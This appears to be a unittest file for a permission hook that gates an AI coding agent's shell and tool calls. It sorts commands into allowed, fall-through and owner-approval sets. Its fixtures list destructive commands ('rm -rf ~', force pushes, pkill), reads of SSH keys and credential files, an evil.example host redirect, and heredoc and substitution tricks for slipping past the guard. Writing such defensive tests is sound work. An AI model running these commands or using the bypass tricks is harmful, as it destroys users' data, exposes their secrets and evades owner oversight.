#!/usr/bin/env python3
"""SPE-119 routine read-only hook and its installer. Offline: no claude process, settings copies in a temp dir."""
import importlib.util
import json
import os
import pathlib
import subprocess
import sys
import tempfile
import unittest

sys.dont_write_bytecode = True
ROOT = pathlib.Path(__file__).resolve().parents[1]
HOOK = ROOT / ".claude/hooks/routine-readonly-hook.py"
spec = importlib.util.spec_from_file_location("hook", HOOK)
hook = importlib.util.module_from_spec(spec)
spec.loader.exec_module(hook)
ispec = importlib.util.spec_from_file_location("inst", ROOT / "scripts/readonly-hook-install.py")
inst = importlib.util.module_from_spec(ispec)
ispec.loader.exec_module(inst)
CWD = str(ROOT)
MV = os.path.expanduser("~/Bryant-Developments/coding-agent-environment-main-view")

# Shapes taken from real Remote Control prompts (Agentic Rust Engineering, Circinus), then equivalents.
ALLOW = [
    "python3 %s/scripts/owner-merge-gate.py check --repo o/r --pr 5 --owners me --settings %s 2>&1 | head -40" % (MV, os.path.expanduser("~/.claude/settings.json")),
    "cat ~/.claude/projects/-Users-x/memory/MEMORY.md | head -30", "cat ~/.claude/skills/x/SKILL.md",
    'S=/tmp/x; grep -v "waiting for a heavy lane" $S/ws-run2.log | tail -40; echo ---; grep -c foo $S/ws-run2.log',
    "sed -n 40,80p README.md; sed -n 170,235p README.md; cat .gitignore",
    "cd /tmp && git log --oneline -5 && git status --short | head",
    "tail -n 2 README.md | cut -c1-160; date -u; df -g /tmp | tail -1 | awk '{print $4}'; cd %s && python3 scripts/disk-admission.py queue status --json" % MV,
    "python3 %s/scripts/disk-admission.py queue status --json ." % MV,  # rtk appends a bare ` .`
    'until grep -q "^HEAVY_RUN_EXIT=" /tmp/a.log; do sleep 30; done; grep -v x /tmp/a.log | tail -15',
    'until grep -q x /tmp/a.log; do sleep 1; if [ -f /tmp/stop ]; then break; fi; done; echo done',
    'tail -n 0 -F /tmp/a.out | grep --line-buffered -E "a|b"',
    "rtk read README.md --tail-lines 2 | cut -c1-160", "rtk read README.md --max-lines 20", "rtk grep -v x README.md | tail -40", "rtk git status", "rtk wc -l README.md",
    "rtk grep marker src", "wc -l README.md | head", "git ls-files | wc -l", "stat README.md", "head -c 100 README.md", "cat README.md 2>/dev/null | head -3",
    "sed -n '1,5p' README.md", "sed -n -e 1p README.md", "sort README.md | uniq -c | head", "sort -k2,2 -n README.md | head", "sort -u README.md",
    "cargo metadata --offline --format-version 1 | head -c 200", "printf '%s\n' a", "[ -f README.md ] && echo yes", "git diff --stat | tail -3", "git log --oneline -5 --format=%H", "gh pr view 5 --repo o/r --json state",
    "find . -name '*.py' -type f | wc -l", "jq .a /tmp/x.json", "diff -u README.md /tmp/x", "python3 %s/scripts/memory-admission.py check --weight heavy" % MV,
]
NO_ASK = [
    'git restore --staged doc.md && mv doc.md /private/tmp/claude-501/s/doc.md && git commit -q -m "✅ (eval): msg\n\nbody mentions rm -rf and pkill (eval)\n"',
    "git worktree add ../w2 -b v1/H/docs/x origin/main 2>&1|tail -1; cd ../w2 && python3 - <<'EOF'\nopen('a','w').write('x')\nEOF\ngit add -A",
    "git restore --staged docs/x.md", "git worktree move . ../new-name", "git worktree add ../x -b feat/y origin/main 2>&1 | tail -2; cd ../x && python3 -c \"print(1)\"",
    "git worktree add -b n ../x -q", 'gh pr comment 5 --repo o/r --body "verdict PASS; then gh pr merge 5 and rm -rf build are separate steps"', "cat <<'EOF' >/dev/null\nrm -rf x; git push --force; gh pr merge 1\nEOF",
    "rm -rf /private/tmp/claude-501/scratch-x", "rm -f /tmp/claude-501/a.log",
]
FALLTHROUGH = [
    "A=1 <README.md; echo", "echo; A=1 <README.md", "A=1 <README.md && echo", "A=1 <README.md | cat", "A=1; B=2 <README.md; echo", "if true; then A=1 <README.md; fi",
    "cd /tmp <README.md; echo", "for x in a <README.md; do echo; done",
    "if true; then <README.md; fi", "if true; then echo; else <README.md; fi", "if <README.md; then echo; fi", "if true; then echo; elif <README.md; then echo; fi",
    "until <README.md; do sleep 1; done", "while true; do <README.md; done", "if ! <README.md; then echo; fi", "if true; then true; fi <README.md", "for x in a; do echo; done <README.md",
    "READNULLCMD=sh; echo hi; < README.md", "NULLCMD=sh; echo hi; < README.md", "echo hi; < README.md", "MY_LOG=x; echo $MY_LOG", "REPLY=1; ls", "for MY_LOG in a; do echo hi; done",
    "cd zz; cd ../..; cat .claude.json", "cd zz || cd ../..; cat .claude.json", "for x in 1 2; do cd ..; done; cat .claude.json", "cat ~+/../../.claude.json",
    "cd ~; cd /tmp; cat ~-/.claude.json", "cdpath=~/.config; cd gh; cat hosts.yml", "path=/tmp/x; ls", "GH_HOST=evil.example; gh pr view 1 --repo o/r",
    "RIPGREP_CONFIG_PATH=/x; ls", "gh pr view https://evil.example/o/r/pull/1", "gh pr view 1 --repo evil.example/o/r", "cat ~/.sentryclirc",
    "printf -vx y", "printf -- '%s' a",
    "printf -v 'a[$(echo X)]' x", "[ -v 'a[$(echo X)]' ]", "test -v x", "for PATH in /tmp; do cat x; done", "for HOME in /tmp; do ls; done", "rtk grep x . -- --pre ./a.sh",
    "rtk grep x . -- --hidden", "rtk grep . . -g '.[e]nv'", "rtk grep . ~/Bryant-Developments", "rtk grep . ..", "gh pr view 1 --json body -cq env", "git diff --help", "git log -h",
    "cd ~bryant; cat .claude.json", "cargo metadata --offline --locked ; frobnicate", "env X=1 ls", "FOO=1 ls; echo hi",
    "sed -n 1p README.md > /tmp/o", "sed -i s/a/b/ README.md", "sed -n 'w /tmp/x' README.md", "sed -n '1e rm -rf /tmp/x' README.md", "sed -ni 1p README.md",
    "sed --in-pl s/a/b/ README.md", "rm sed-notes.txt", "./sed-notes.txt", "python3 sed-notes.py", "git push --force origin main", "gh pr merge 5 --repo a/b",
 "echo $(whoami)", "cat `ls`", "FOO=1 cat README.md", "find . -name x -delete", "awk 'BEGIN{system(\"rm x\")}'",
    "sort -o x README.md", "sort --out=/tmp/x README.md", "sort --outp /tmp/x README.md", "sort -ro /tmp/x README.md", "sort --compress-program=sh README.md",
    "uniq README.md /tmp/x", "uniq README.md - ", "rtk proxy git status", "echo hi >> /tmp/x", "cat README.md &", "git -c core.pager=x log", "xargs rm", "ps aux",
    "git diff --output=/tmp/x", "git diff --ou=x", "git diff --ex x", "cargo metadata", "cargo test", "cargo build --artifact-dir x", "pytest -x", "python3 -m pytest -qp evil",
    "echo $UNSET", "jq -n env", "jq -f x.jq", "jq --rawfile a README.md .", "cat README.md; rm x", "cat README.md | tee /tmp/x", "git branch -D x",
    "git branch --set-upstream-to=origin/main", "git branch -uorigin/main", "git tag -n -d v1", "git remote get-url origin", "gh api -X DELETE /repos/a/b",
    "gh pr view 1 --json title --jq env", "gh pr view 1 -q env", "python3 scripts/disk-admission.py queue advance", "python3 /tmp/evil/scripts/disk-admission.py status",
    "python3 %s/scripts/memory-admission.py check --reserve x" % CWD, "cat <<EOF\nx\nEOF", "(cat README.md)", "rtk read README.md --skip-env", "date -s 1200",
    "cat a # '\nrm -rf /tmp/zz\n# '", "PATH=/tmp/bin; ls", "GIT_EXTERNAL_DIFF=/tmp/x; git diff", "IFS=a; ls", "HOME=/x; cat ~/known_hosts", "diff -rN /nonexistent ~",
    "diff -r ~ /tmp", "grep --rec -n AKIA ~", "grep --dir=recurse x ~", "grep -r x .", "rtk grep -. foo ~", "rtk grep foo ~", "rtk grep foo /etc", "tree -ao /tmp/x",
    "tree --output=/tmp/x", "file -C -m /tmp/x", "cd -", "cd -P x", "git branch newname", "git branch -f x", "awk 'BEGIN{ARGV[1]=\".env\"}1' README.md", "tree -I -o x", "echo a;; echo b",
]
ASK = [
    "rm -rf /tmp/x; python3 - <<'E'\nimport os;os.system('rm -rf ~')\nE",
    'b""ash -c "pkill y"', 'b=bash; $b -c "pkill y"',
    "rm -rf /tmp/{a,../Users}", "timeout 5 pkill x", "nice -n 5 rm -rf ~/x", "foo 'x'; bar $(pkill y)",
    "git commit -m \"$(. /dev/stdin)\" <<'E'\npkill x\nE", "git commit -m \"$(sh)\" <<'E'\npkill x\nE",
    "git -c alias.c='!python3' c <<'E'\nos.system('pkill x')\nE", "git -c alias.c='!lua' c <<'E'\nos.execute('pkill x')\nE",
    "python3 - <<'E'\nimport os;os.system('rm -rf ~')\nE", "node <<'E'\nexecSync('pkill x')\nE", "cat <<'E' | python3\nimport os;os.system('pkill x')\nE", '/bin/bash -c "pkill x"', '\\bash -c "pkill x"',
    'echo "$(echo "a")" ; pkill x ; echo "b"',
    'bash -c "rm -rf ~/x"', "sh -c 'git clean -fdx'", 'eval "rm -rf ~/x"', 'FOO=1 bash -c "rm -rf ~/x"', 'ssh h "rm -rf /"', "python3 -c \"import os;os.system('rm -rf ~')\"",
    'bash <<"EOF"\nrm -rf ~/x\nEOF', "cat <<'E' | bash\nrm -rf ~/x\nE\n", "echo \"a'b\" ; pkill x ; echo 'c\"", "ln -s ~ /tmp/zz; rm -rf /tmp/zz/sub", "cd /tmp && rm -rf foo",
    "rm -rf /tmp/a/", "rm -rf /tmp/a/../b",
    "gh --repo o/r pr merge 5", "gh -R o/r pr merge 5", "git push origin :main", "git branch -rd origin/x", "git reset --ha", "rm a -rf $(x)", "git restore .", "git checkout -f x",
    "git update-ref -d refs/heads/x", "git gc --prune=now",
    "cat ~/.CLAUDE.json", "cat ~/.Claude/.credentials.json", "cat ~/.claude.json.backup", "cat ~/**/.claude.json", "cat ~/.codex/auth.json", "cat ~/.wrangler/config/default.toml",
    "cat ~/.cache/gh/x", "FOO=1 ls; pkill x", "ls > o; pkill x", "ls $(x); rm -rf /", "env X=1 rm -rf x", "sudo -n rm -rf x", "/bin/rm -rf x",
    "xargs rm -rf", "rm --rec x", "find . -delete", "git push --force-with-lease", "git push origin +main", "git push -f", "git reset --hard HEAD~1", "git clean -fd",
    "git branch -D x", "git tag -d v1", "gh pr merge 5", "git stash drop",
    "git worktree add -f ../x", "git worktree add -b n ../x $'\\x2df'", "git worktree add -b n ../x $F", "git worktree add -b $B ../x", "git worktree add -b n ../x main $@",
    "git --git-dir /x worktree add -b n ../x", "GIT_DIR=/x git worktree add -b n ../x", "git worktree add -bf n ../x", "git worktree add ../x -f", "git worktree add --for ../x", "git worktree add --lo ../x", "git -c core.hooksPath=/x worktree add ../x", "git worktree add -fb y ../x", "rtk git worktree add --force ../x", "git worktree add -B x ../x", "git -C /tmp/r worktree remove x", "pkill -TERM -f foo", "kill 99999", "rm -rf build", "rm -f x", "rtk proxy pkill x",
    "cat README.md; git worktree add -f ../x", "frobnicate; pkill x",  # credential stores: never silent, never a hook allow; the owner can authorize a disclosure
    "cat ~/.ssh/id_rsa", "cat .env", "cat config/production.env", "cat app.env", "cat ~/.claude/settings.json", "rtk read ~/.claude.json", "cat *.pem", "cat ~/.ss?/id_rsa",
    "git show HEAD:.env", "git show HEAD:config/prod.env", "cat ~/.vault-token", "cat ~/.boto", "cat ~/.m2/settings.xml", "cat ~/.zsh_sessions/x", "cat ~/.zshrc", "cd; cat .ssh/config", "cat /dev/stdin",
    "grep x ~/.aws/credentials", "file -f.env x", "cat --  ~/.ssh/config", "cd ~/.ssh && ls", "S='a b'; cat $S",
]


def decide(tool, **tin):
    return hook.decide({"tool_name": tool, "tool_input": tin, "cwd": CWD})[0]


class Bash(unittest.TestCase):
    def test_allow(self):
        for c in ALLOW:
            self.assertTrue(decide("Bash", command=c), c)
            self.assertTrue(decide("Monitor", command=c), c)

    def test_routine_writes_are_not_asked_about(self):
        for c in NO_ASK:
            self.assertNotEqual(decide("Bash", command=c), "ask", c)

    def test_fall_through(self):
        for c in FALLTHROUGH:
            self.assertIn(decide("Bash", command=c), (False, "ask"), c)  # never allow; a dangerous keyword may turn the fall-through into an ask

    def test_credential_reads_ask(self):
        for c in ASK:
            ok = decide("Bash", command=c)
            self.assertIn(ok, ("ask", False), c)  # an unknown-variable or syntax reject may fall through instead; it must never allow
            self.assertNotEqual(ok, True, c)
        for c in ASK[:60]:
            if c.startswith(('cat ~/**', 'S=')):
                continue
            self.assertEqual(decide("Bash", command=c), "ask", c)

    def test_git_add_of_a_project_config_dotfile_is_not_asked_about(self):
        # Regression: a Libra v0.0.6 worker `git add web/.gitignore web/.npmrc ...` was asked about because .npmrc is on the credential-path list.
        with tempfile.TemporaryDirectory() as t:
            t = os.path.realpath(t)
            os.makedirs(os.path.join(t, "wt/web"))
            pathlib.Path(t, "wt/.git").write_text("gitdir: x\n")
            pathlib.Path(t, "wt/web/.npmrc").write_text("save-exact=true\nengine-strict=true\n")
            pathlib.Path(t, "wt/web/.yarnrc").write_text("//registry.npmjs.org/:_authToken=abc\n")
            os.symlink(os.path.expanduser("~/.npmrc"), os.path.join(t, "wt/web/link.npmrc"))
            cwd = os.path.join(t, "wt")

            def d(c):
                return hook.decide({"tool_name": "Bash", "tool_input": {"command": c}, "cwd": cwd})[0]
            self.assertNotEqual(d("git add web/.gitignore web/.npmrc web/package.json\ngit commit -q -m x"), "ask")
            self.assertEqual(d("git add web/.yarnrc"), "ask")  # credential-shaped text keeps the ask
            self.assertEqual(d("cat web/.npmrc"), "ask")  # reading it is still a credential read
            self.assertEqual(d("git add ~/.npmrc"), "ask")
            self.assertEqual(d("git add ../.npmrc"), "ask")
            self.assertEqual(d("git add web/.np*"), "ask")
            self.assertEqual(d("git add web/link.npmrc"), "ask")  # a symlink to a credential file
            self.assertEqual(d("git diff web/.yarnrc"), "ask")
            self.assertEqual(d("git add web/.npmrc; cat ~/.npmrc"), "ask")  # a later stage is still checked
            self.assertEqual(d("git add web/.npmrc && cat web/.npmrc"), "ask")
            self.assertEqual(d("git -C %s add web/.npmrc" % cwd), "ask")  # a global option before the verb forfeits the exemption
            self.assertEqual(d("git --attr-source add log -p web/.npmrc"), "ask")
        self.assertEqual(hook.decide({"tool_name": "Bash", "tool_input": {"command": "git add .npmrc"}, "cwd": os.path.expanduser("~")})[0], "ask")  # HOME is never a project

    def test_filename_containing_sed_grants_nothing(self):
        self.assertFalse(decide("Bash", command="rm sed-notes.txt"))
        self.assertFalse(decide("Bash", command="cat README.md; ./sed -n 1p x"))

    def test_glob_expanding_to_a_credential_file_asks(self):
        with tempfile.TemporaryDirectory() as t:
            pathlib.Path(t, ".env").write_text("K=v\n")
            pathlib.Path(t, "notes.txt").write_text("x\n")
            for cmd in ("cat .e*", "cat .en?"):
                self.assertEqual(hook.decide({"tool_name": "Bash", "tool_input": {"command": cmd}, "cwd": t})[0], "ask", cmd)
            self.assertTrue(hook.decide({"tool_name": "Bash", "tool_input": {"command": "cat n*.txt"}, "cwd": t})[0])

    def test_cd_through_a_symlink_and_dotdot(self):
        with tempfile.TemporaryDirectory() as t:
            os.makedirs(os.path.join(t, "real", "sub"))
            os.symlink(os.path.expanduser("~/.ssh"), os.path.join(t, "link"))
            for cmd in ("cd link && ls", "cd link/.. && cat .ssh/config", "cd real/sub/../../link; cat config"):
                self.assertNotEqual(hook.decide({"tool_name": "Bash", "tool_input": {"command": cmd}, "cwd": t})[0], True, cmd)

    def test_failed_cd_keeps_the_original_directory(self):
        home = os.path.expanduser("~")
        for cmd in ("cd /nonexistent/x || cat .claude.json", "cd /nonexistent/x; cat .claude.json"):
            self.assertEqual(hook.decide({"tool_name": "Bash", "tool_input": {"command": cmd}, "cwd": home})[0], "ask", cmd)

    def test_rtk_grep_needs_a_project_cwd(self):
        home = os.path.expanduser("~")
        for cwd in (home, "/tmp", "/", "/Users"):
            self.assertNotEqual(hook.decide({"tool_name": "Bash", "tool_input": {"command": "rtk grep x ."}, "cwd": cwd})[0], True, cwd)
        with tempfile.TemporaryDirectory() as t:
            pathlib.Path(t, "a.txt").write_text("x\n")
            self.assertTrue(hook.decide({"tool_name": "Bash", "tool_input": {"command": "rtk grep x ."}, "cwd": t})[0])
            pathlib.Path(t, "credentials.json").write_text("{}")
            self.assertEqual(hook.decide({"tool_name": "Bash", "tool_input": {"command": "rtk grep x ."}, "cwd": t})[0], "ask")

    def test_other_tools_untouched(self):
        self.assertIsNone(decide("Edit", file_path="x"))


class Agent(unittest.TestCase):
    def test_dispatch(self):
        self.assertTrue(decide("Agent", subagent_type="general-purpose", prompt="READ-ONLY adversarial review of PR 25 ..."))
        self.assertTrue(decide("Agent", subagent_type="Explore", prompt="find x"))
        self.assertFalse(decide("Agent", subagent_type="Explore", prompt="find x", mode="bypassPermissions"))
        self.assertFalse(decide("Agent", subagent_type="Explore", prompt="find x", isolation="remote"))
        self.assertFalse(decide("Agent", subagent_type="general-purpose", prompt="Fix the bug and push"))
        self.assertFalse(decide("Agent", subagent_type="opus-architect", prompt="design"))
        self.assertFalse(decide("Agent", subagent_type="haiku-worker", prompt="READ-ONLY"))


class OtherTools(unittest.TestCase):
    def test_native_read(self):
        self.assertTrue(decide("Read", file_path=str(ROOT / "README.md")))
        self.assertEqual(decide("Read", file_path=os.path.expanduser("~/.ssh/id_rsa")), "ask")
        self.assertEqual(decide("Read", file_path=os.path.expanduser("~/.claude/settings.json")), "ask")
        self.assertEqual(decide("Read", file_path="/x/app/.env"), "ask")
        self.assertTrue(decide("Read", file_path=str(ROOT / ".env.example")))
        self.assertIsNone(decide("Read", file_path="/etc/hosts"))  # outside the project roots: the normal decision applies

    def test_claude_docs_are_readable_secrets_are_not(self):
        h = os.path.expanduser("~/.claude")
        self.assertTrue(decide("Read", file_path=h + "/skills/x/SKILL.md"))
        self.assertTrue(decide("Read", file_path=h + "/projects/-Users-x/memory/MEMORY.md"))
        self.assertEqual(decide("Read", file_path=h + "/settings.json"), "ask")
        self.assertEqual(decide("Read", file_path=h + "/skills/x/.env"), "ask")
        self.assertNotEqual(decide("Read", file_path=h + "/skills/x/token.json"), True)
        self.assertEqual(decide("Read", file_path=h + "/skills/../settings.json"), "ask")

    def test_ordinary_worktree_add_is_not_asked(self):
        for cmd in ("git worktree add -b feat/x ../wt-x origin/main", "rtk git worktree add ../wt-y -b feat/y", "git worktree add --detach ../x", "git worktree add -q ../x main",
                    "git worktree add ../x main --track", "git worktree add --no-checkout -b n ../x", "git worktree add -b n ../x main --quiet"):
            self.assertNotEqual(decide("Bash", command=cmd), "ask", cmd)

    def test_internal_and_jira(self):
        for tool in ("ScheduleWakeup", "ReadNotifications", "ToolSearch"):
            self.assertTrue(decide(tool, prompt="x", delaySeconds=60))
        self.assertFalse(decide("SendMessage", to="uds:/tmp/cc-socks/1.sock", message="status"))  # no such socket
        self.assertFalse(decide("SendMessage", to="alice", message="status"))
        self.assertTrue(decide("SendMessage", to="ab688205e1e64e3bf", message="status"))
        self.assertFalse(decide("SendMessage", to="bridge:session_01X", message="x"))
        self.assertEqual(decide("SendMessage", to="peer", message="token ghp_" + "a" * 30), "ask")
        self.assertTrue(decide("mcp__claude_ai_Atlassian_Rovo__transitionJiraIssue", issueIdOrKey="X-1"))
        self.assertTrue(decide("mcp__plugin_atlassian_atlassian__addCommentToJiraIssue", body="done"))
        self.assertIsNone(decide("mcp__claude_ai_Atlassian_Rovo__someNewTool"))
        self.assertIsNone(decide("mcp__neon__delete_project"))
        self.assertEqual(decide("mcp__claude_ai_Atlassian_Rovo__addCommentToJiraIssue", body="key AKIA" + "A" * 16), "ask")


class FalseAsks(unittest.TestCase):
    """HORO-2886: asks the owner never needed (python heredoc words, temp-dir cleanup, own tool results) are gone; every real gate stays."""
    SCR = "/private/tmp/claude-501/-Users-bryant-X/SESSIONID1/scratchpad"
    SID = "SESSIONID1"

    def d(self, command, sid=SID):
        return hook.decide({"tool_name": "Bash", "tool_input": {"command": command}, "cwd": CWD, "session_id": sid})[0]

    def test_python_heredoc_body_words_do_not_ask(self):
        self.assertIsNot(self.d("python3 - <<'EOF'\n# do not kill, rm -rf nothing\nprint('kill rm -rf')\nEOF"), "ask")
        self.assertIsNot(self.d("rtk uv run python - <<'EOF'\nprint('pkill')\nEOF"), "ask")

    def test_python_that_shells_out_to_a_dangerous_operation_still_asks(self):
        self.assertEqual(self.d("python3 - <<'EOF'\nimport subprocess\nsubprocess.run('rm -rf /Users/x/y', shell=True)\nEOF"), "ask")
        self.assertEqual(self.d("python3 - <<'EOF'\nimport os\nos.system('pkill -f x')\nEOF"), "ask")

    def test_other_heredoc_consumers_and_dangerous_openers_still_ask(self):
        self.assertEqual(self.d("bash <<'EOF'\nrm -rf /Users/x/y\nEOF"), "ask")
        self.assertEqual(self.d("pkill -f mutate.py; python3 - <<'EOF'\nprint(1)\nEOF"), "ask")
        self.assertEqual(self.d("rm -rf /Users/x/y; python3 - <<'EOF'\nprint(1)\nEOF"), "ask")

    def test_text_written_with_cat_heredoc_does_not_ask_but_running_it_does(self):
        self.assertIsNot(self.d("cat > /tmp/notes.md <<'EOF'\nstep: rm -rf build; pkill -f x; git push --force\nEOF"), "ask")
        self.assertEqual(self.d("cat > /tmp/notes.md <<'EOF'\nx\nEOF\nrm -rf /Users/x/y"), "ask")
        self.assertEqual(self.d("bash <<'EOF'\nrm -rf /Users/x/y\nEOF"), "ask")
        self.assertEqual(self.d("cat <<EOF | bash\nrm -rf /Users/x/y\nEOF"), "ask")

    def test_temp_dir_cleanup_in_a_compound_command_falls_through(self):
        for c in ("S=%s/w; rm -rf $S && mkdir -p $S && cargo new --lib a 2>&1 | tail -3" % self.SCR, "rm -rf %s/w && mkdir -p %s/w" % (self.SCR, self.SCR)):
            self.assertIs(self.d(c), False, c)  # no hook decision: the normal permission decision applies, the hook never allows a delete

    def test_cleanup_that_is_not_provably_temp_still_asks(self):
        for c in ("rm -rf /Users/bryant/Bryant-Developments/x && mkdir y", "rm -rf $S && mkdir -p $S", "rm -rf /private/tmp && mkdir y", "rm -rf %s/../x && mkdir y" % self.SCR,
                  "rm -rf %s/*  && mkdir y" % self.SCR, "S=/Users/bryant/x; rm -rf $S && mkdir y", "ln -s ~ /tmp/zz; rm -rf /tmp/zz/sub && mkdir y"):
            self.assertEqual(self.d(c), "ask", c)

    def test_bypass_attempts_found_in_review_still_ask(self):
        S = self.SCR
        for c in ("bash <<'A'\npython3 - <<'EOF'\nA\nrm -rf /Users/x/y\nEOF",                       # nested heredoc: the python opener sits inside another consumer's body
                  "python3 - <<'EOF'\nprint(1)\nEOF\nbash <<'B'\nrm -rf /Users/x/y\nB",           # second heredoc is not a python one
                  "python3 - <<'EOF' | bash\nprint(1)\nEOF\nrm -rf /Users/x/y",                   # pipe to a shell from the opener line
                  "python3 - <<'EOF'; rm -rf /Users/x/y\nprint(1)\nEOF",                             # command after the opener
                  "bash -c \"python3 - <<'EOF'\nrm -rf /Users/x/y\nEOF\"",                          # inside a quoted string a shell runs
                  "python3 <<<'x'; rm -rf /Users/x/y",                                                # here-string
                  "S=/tmp/a; for S in /Users/x/y; do rm -rf $S; done && mkdir z",                    # loop variable rebinding
                  "S=/tmp/a; S=/Users/x/y; rm -rf $S && mkdir z",                                    # reassigned
                  "S=/tmp/a; read S; rm -rf $S && mkdir z",
                  "rm -rf relative/dir && mkdir z",                                                  # relative operand
                  "cd /Users/x && rm -rf /tmp/a /Users/x/y && mkdir z",                              # extra operand outside temp
                  "mkdir /tmp/a && rm -rf /tmp/a/b",                                                 # rm is not the first command
                  "tar xf x.tar -C /tmp/a; rm -rf /tmp/a/link/sub",
                  "pkill -f %s/x; pkill -f mutate.py" % S,                                           # second pkill is broad
                  "pkill -f /tmp/a",                                                                 # not this session's scratchpad
                  "pkill -f %s/.*" % S, "pkill -f %s/a+b" % S):                                      # regex metacharacters
            self.assertEqual(self.d(c), "ask", c)

    def test_pkill_of_another_sessions_scratchpad_asks(self):
        self.assertEqual(self.d("pkill -f %s/mutate.py" % self.SCR, sid="OTHERSESS1"), "ask")

    def test_pkill_needs_a_precise_temp_path(self):
        self.assertIs(self.d("pkill -f %s/mutate.py; echo ok" % self.SCR), False)
        self.assertEqual(self.d("pkill -f mutate.py"), "ask")
        self.assertEqual(self.d("pkill -f /Users/bryant/x/mutate.py"), "ask")
        self.assertEqual(self.d("kill -9 1234; echo ok"), "ask")

    def test_only_this_sessions_tool_results_are_readable(self):
        base = os.path.expanduser("~/.claude/projects/-Users-bryant-Bryant-Developments-libra")
        def read(path, sid=self.SID):
            return hook.decide({"tool_name": "Read", "tool_input": {"file_path": path}, "cwd": CWD, "session_id": sid})
        self.assertEqual(read(base + "/SESSIONID1/tool-results/a.txt"), (True, "own-tool-results"))
        self.assertEqual(read(base + "/OTHERSESS1/tool-results/a.txt")[0], "ask")
        self.assertEqual(read(base + "/SESSIONID1.jsonl")[0], "ask")
        self.assertEqual(read(base + "/SESSIONID1/tool-results/../x.txt")[0], "ask")
        self.assertEqual(read(base + "/SESSIONID1/tool-results/a.txt", sid="")[0], "ask")

    def test_governance_diagnostics_are_readable_but_settings_and_secrets_are_not(self):
        for c in ("cat ~/.claude/owner-merge-runner-allowlist.json", "cat ~/.claude/hooks/routine-readonly-hook.py | head -5", "ls ~/.claude/owner-merge-evidence/x.json"):
            self.assertIsNot(self.d(c), "ask", c)
        for c in ("cat ~/.claude/settings.json", "cat ~/.claude/settings.local.json", "cat ~/.claude/projects/-Users-x/abc.jsonl", "cat ~/.claude/hooks/../settings.json"):
            self.assertEqual(self.d(c), "ask", c)

    def test_each_reason_has_its_own_text_and_only_credentials_say_credential(self):
        for why in ("recursive-or-forced-delete", "process-kill", "gh-destructive", "worktree-change", "dangerous-keyword", "discard-work"):
            self.assertNotIn("credential", hook.ask_text(why), why)
        self.assertIn("credential", hook.ask_text("credential-path"))
        self.assertIn("owner-merge-runner", hook.ask_text("gh-destructive"))
        self.assertTrue(hook.ask_text("something-new").startswith("routine-readonly-hook:"))


class Output(unittest.TestCase):
    def run_hook(self, event):
        with tempfile.TemporaryDirectory() as t:
            env = dict(os.environ, ROUTINE_READONLY_HOOK_LOG=os.path.join(t, "d.jsonl"))
            r = subprocess.run([sys.executable, str(HOOK)], input=json.dumps(event), capture_output=True, text=True, env=env)
            log = open(os.path.join(t, "d.jsonl")).read() if os.path.exists(os.path.join(t, "d.jsonl")) else ""
        return r, log

    def test_allow_or_ask_never_deny(self):
        r, log = self.run_hook({"tool_name": "Bash", "tool_input": {"command": "cat README.md"}, "cwd": CWD})
        self.assertEqual(json.loads(r.stdout)["hookSpecificOutput"]["permissionDecision"], "allow")
        self.assertNotIn("README", log)  # the log keeps a hash, never the command text
        r, _ = self.run_hook({"tool_name": "Bash", "tool_input": {"command": "frobnicate --now"}, "cwd": CWD})
        self.assertEqual((r.returncode, r.stdout), (0, ""))
        r, _ = self.run_hook({"tool_name": "Bash", "tool_input": {"command": "cat ~/.ssh/id_rsa"}, "cwd": CWD})
        self.assertEqual(json.loads(r.stdout)["hookSpecificOutput"]["permissionDecision"], "ask")
        r, _ = self.run_hook({"garbage": 1})
        self.assertEqual((r.returncode, r.stdout), (0, ""))


class Installer(unittest.TestCase):
    def test_plan_apply_verify_rollback(self):
        with tempfile.TemporaryDirectory() as t:
            t = pathlib.Path(t)
            live = t / "settings.json"
            live.write_text(json.dumps({"permissions": {"allow": ["A"], "ask": ["B"]}, "hooks": {"PreToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "x"}]}]}}, indent=2) + "\n")
            dest = t / "hooks" / "routine-readonly-hook.py"
            base = ["--live", str(live), "--hook-dest", str(dest), "--hook-src", str(HOOK), "--backup-dir", str(t / "bk")]
            before = live.read_bytes()
            self.assertEqual(inst.main(["apply", *base, "--unmerged-ok", "--expect-hook-sha", "0" * 64, "--expect-live-sha", "0" * 64]), 3)
            self.assertEqual(live.read_bytes(), before)
            hs, ls = inst.hr.sha_bytes(HOOK.read_bytes()), inst.hr.sha_bytes(before)
            self.assertEqual(inst.main(["apply", *base, "--unmerged-ok", "--expect-hook-sha", hs, "--expect-live-sha", ls]), 0)
            new = json.loads(live.read_text())
            self.assertEqual(new["permissions"], {"allow": ["A"], "ask": ["B"]})  # no permission rule touched
            self.assertEqual([g["matcher"] for g in new["hooks"]["PreToolUse"]], ["Bash", "Bash|Monitor", "Agent", inst.MATCHERS[2]])
            self.assertEqual(inst.main(["verify", *base]), 0)
            self.assertEqual(inst.main(["apply", *base, "--unmerged-ok", "--expect-hook-sha", hs, "--expect-live-sha", ls]), 0)  # idempotent
            self.assertEqual(len(json.loads(live.read_text())["hooks"]["PreToolUse"]), 4)
            self.assertEqual(inst.main(["rollback", *base]), 0)
            self.assertEqual(json.loads(live.read_text()), json.loads(before))
            self.assertFalse(dest.exists())


if __name__ == "__main__":
    unittest.main()
